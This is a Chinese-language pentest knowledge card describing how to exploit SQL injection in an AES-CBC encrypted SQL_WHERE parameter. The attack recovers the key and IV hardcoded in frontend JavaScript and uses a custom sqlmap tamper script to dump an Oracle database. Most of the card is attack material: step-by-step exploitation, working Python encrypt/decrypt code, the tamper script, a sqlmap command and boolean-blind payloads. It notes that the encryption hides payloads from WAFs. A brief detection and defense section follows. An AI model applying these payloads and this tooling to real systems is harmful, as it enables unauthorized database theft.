---
id: web-generic-sqli-aes-cbc-encrypted-param-sqlmap-custom-tamper
title: AES 加密 SQL 参数注入：前端 JS 泄露 key/iv 解出 WHERE 片段，自定义 sqlmap tamper 做 AES-CBC+Hex+Base64+URL 编码布尔盲注拖库
type: scenario
domain: web
path: web/generic/sqli
technique: aes-cbc-encrypted-param-sqlmap-tamper
aliases:
- SQL_WHERE AES 注入
- 加密参数 sqlmap tamper
- 前端加密 SQL 注入
- jsBase64.js key iv 泄露
- AES 加密 WHERE 条件注入
- 布尔盲注加密参数
tags:
- sqli
- sqlmap
- tamper
- aes
- cbc
- crypto
- frontend
- base64
- urlencode
- boolean-blind
- oracle
- aspnet
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V720
  verified_at: '2026-11-14T03:14:15+08:00'
  notes: 已对照原文与16张截图核对：POST /Common/GetSqlJson 参数与SQL_WHERE编码链、jsBase64.js的AES-CBC/Pkcs7与key/iv注释、Python解出AND LOGID='admin'、apostrophemask参照、aes.py tamper(AES→hex→base64→quote)、sqlmap识别Oracle并枚举schema均吻合；修正：三张Burp图密文尾部比对确认test与1=1均返回‘测试’、1=2为空（卡内原写test无匹配，已改）；未复跑sqlmap
---

## 一句话结论

当登录/查询接口把 SQL 片段放在加密参数里（如 `SQL_WHERE=URLEncode(Base64(Hex(AES-CBC-PKCS7(明文)))))`）时，先从前端 JS（如 `jsBase64.js`）里找到硬编码的 AES key/iv，本地解密即可看到明文 `AND LOGID='admin'`，确认参数就是拼接进 WHERE 的 SQL；再用三次布尔测试（`AND LOGID='test'`、`... AND 1=1`、`... AND 1=2`）验证注入，最后写一个自定义 sqlmap tamper（AES-CBC 加密 → hex → base64 → URL encode）让 sqlmap 直接跑布尔/时间盲注与 UNION，原文实测识别出 Oracle 后端并枚举出多个 schema。

## 原理

- **加密参数定位**：登录页在账号输入存在用户时会在“用户名”返回查询结果；抓包看到 `POST /Common/GetSqlJson` 的参数 `XML_NAME`、`NODE_NAME`、`SQL_WHERE`，其中 `SQL_WHERE` 的值以 `%3D%3D` 结尾，提示先 URL decode 再 Base64 decode。
- **前端密钥泄露**：F12 源码里 `jsBase64.js` 定义了 `Encrypt(source)`：`key = CryptoJS.enc.Utf8.parse("...")`（注释 32 位）、`iv = CryptoJS.enc.Utf8.parse("...")`（注释 16 位），`CryptoJS.AES.encrypt(srcs, key, {iv, mode: CBC, padding: Pkcs7})` 并返回 `ciphertext.toString()`（hex）。同目录还加载 `aes.js`、`crypto-js.js`、`md5.js`，说明是标准 CryptoJS AES-CBC。
- **编码链**：前端把 JS 的 hex 结果做 Base64，再对整体做 URL encode 作为 `SQL_WHERE` 传输。因此服务端收到后反向：URL decode → Base64 decode 得到 ASCII hex 字符串 → hex decode 得到 AES 密文 → AES-CBC 解密得明文。原文 Python 复现后得到 `AND LOGID='admin'`，说明该参数被直接拼进 SQL 的 WHERE 子句。
- **为什么能注入**：服务端只做了加密传输，没有在解密后对内容做参数化/过滤；攻击者只要能复现加密（key/iv 已在客户端泄露），就能把任意 SQL 片段加密后送入，等价于普通 SQL 注入。
- **布尔验证**：分别加密 `AND LOGID='test'`（账号 test 存在，返回 USRNAME “测试”）、`AND LOGID='test' AND 1=1`（恒真，同样返回“测试”）、`AND LOGID='test' AND 1=2`（恒假，空结果）；1=1 与 1=2 的响应差异证明 WHERE 条件可控且可布尔判断。
- **sqlmap 适配**：sqlmap 内置 tamper（如 apostrophemask）不知道这套加密，必须自定义：tamper 的 `tamper(payload, **kwargs)` 在最后一步把 payload 做 AES-CBC/PKCS7 → hex → Base64 → URL encode，返回给 sqlmap 作为参数值；其余固定参数（`XML_NAME`、`NODE_NAME`）保持合法，注入点标记在 `SQL_WHERE`。原文用该 tamper 跑出了布尔盲注、时间盲注和 Oracle UNION，确认后端为 Oracle，并列出数据库/schema。
- **边界**：key/iv 必须与前端一致（32 字节 key 对应 AES-256，16 字节 IV，CBC/Pkcs7）；如果服务端还有时间戳/签名/一次性 token，需要同步在 tamper 中复现；不同加密库的填充/hex 大小写/BOM 会造成解密失败。

## 触发条件

- 目标接口存在由前端加密的 SQL 参数，且能从前端 JS/配置中获取 AES key/iv（硬编码或可推导）。
- 服务端解密后把明文直接拼进 SQL（无参数化/过滤），并有可观测的布尔差异或报错/时间差异。
- 攻击者能用 Python（pycryptodome 等）复现加密链，并能运行 sqlmap 自定义 tamper。
- 仅用于授权渗透测试；不要在未授权系统上拖库。

## 利用步骤

1. 抓包找可疑参数（高熵、Base64/URL 特征、固定长度），尝试 URL decode + Base64 decode，观察是否为 hex 字符串。
2. 在 F12 的 Sources 中搜索 `AES`、`key`、`iv`、`CryptoJS`，定位 `jsBase64.js` 一类加密函数，抄下 key/iv、模式（CBC）与填充（Pkcs7）。
3. 用 Python 复现解密：URL decode → Base64 decode → unhexlify → AES-CBC decrypt → unpad，得到明文 SQL 片段（如 `AND LOGID='admin'`）。
4. 复现加密后做布尔测试：`AND LOGID='test' AND 1=1` 与 `AND LOGID='test' AND 1=2`，对比响应（用户名回显/JSON 数组长度）。
5. 写 sqlmap tamper `aes.py`：AES-CBC 加密 payload、hexlify、base64、urllib.quote；放到 sqlmap 的 `tamper/` 目录。
6. 用请求文件或 URL 指定注入点为 `SQL_WHERE`，其他参数固定；`sqlmap -r req.txt --tamper=aes --dbms=oracle --batch` 跑布尔/时间盲注或 UNION。
7. 枚举 schema/表/列，导出目标数据；记录 payload 与响应作为证据。

## PoC

加密/解密（与前端等价）：

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import binascii, base64

KEY = b"<32-byte key from jsBase64.js>"
IV  = b"<16-byte iv from jsBase64.js>"

def enc(plain: str) -> str:
    ct = AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(plain.encode(), 16))
    return base64.b64encode(binascii.hexlify(ct)).decode()

def dec(param: str) -> str:
    ct = binascii.unhexlify(base64.b64decode(param))
    return unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct), 16).decode()

print(dec("NGFkMzRkZWEyYjgxYzcyMWY0YTg3YTEzYzU5MzJmNTY5YzA3MWVjZDE2MGM3ZjIzZDNmYzliNDg1NTlmZGMxZg=="))
# -> AND LOGID='admin'
```

sqlmap 自定义 tamper（`tamper/aes.py`）：

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from base64 import b64encode
import binascii, urllib

KEY = b"<32-byte key>"
IV  = b"<16-byte iv>"

def dependencies():
    pass

def tamper(payload, **kwargs):
    ct  = AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(payload.encode(), AES.block_size))
    hexs = binascii.hexlify(ct).decode()
    b64  = b64encode(hexs.encode()).decode()
    return urllib.quote(b64)
```

sqlmap 调用（原文实测识别 Oracle 并列出 schema）：

```bash
sqlmap -r request.txt -p SQL_WHERE --tamper=aes --dbms=oracle --batch --dbs
```

布尔测试明文（加密后发送）：

```text
AND LOGID='test'                -> 返回 USRNAME“测试”（账号 test 存在）
AND LOGID='test' AND 1=1        -> 返回 USRNAME“测试”
AND LOGID='test' AND 1=2        -> 空结果
```

## 变体与关联

- **密钥来源变体**：key/iv 硬编码在 JS（本卡）、放在 JWT/localStorage、由接口下发；可参考 [[code-analysis-reverse-obfuscation-jwt-secretkey-secretiv-aes-cbc-traffic]] 与 [[code-analysis-reverse-obfuscation-js-aes-zeropadding-authorization-key]] 的逆向方法。
- **编码链变体**：AES 后可能接 Base64（无 hex）、Hex 大写、URL 双重编码、gzip/JSON 包裹；按实际前端函数逐步复现。
- **注入位置变体**：加密参数可能位于 JSON body、Cookie、整段请求体；sqlmap 的 tamper 只处理注入点值，必要时用 `--data`/`-r` 固定其余字段。
- **关联**：[[web-generic-sqli-metinfo-search-para-base64-blind]]（Base64 编码参数的盲注）、[[web-generic-sqli-json-unicode-escape-charunicodeescape-mssql]]（编码差异导致 payload 变形）。
- **边界**：key/iv 不泄露且无法从流量推导时不可用；服务端加签/时间戳/防重放时需先复现签名；加密参数若在服务端解密后才拼接，WAF 无法看到明文 payload，这也是绕过检测的原因之一。

## 检测与防御

- 开发侧：不要把 AES key/iv 放在前端 JS 或客户端可读存储；加密只解决传输层机密性，不能替代服务端鉴权与输入校验；SQL 一律参数化，禁止把解密后明文拼进 WHERE。
- 检测：接口出现高熵/Base64/URL 编码参数且响应存在布尔或时间差异；同一参数短时间内大量不同密文；解密后日志中出现 SQL 关键字（若网关可解密，应在网关做 SQL 语法/异常检测）。
- 防御：在网关侧解密后再做 WAF/参数校验；对加密参数增加签名与服务器侧上下文绑定（时间戳、nonce、用户会话）；限制同一会话的查询频率与错误次数。
- 测试注意：拖库行为影响大，只在授权范围与最小必要数据下验证；不要对生产数据做批量导出。
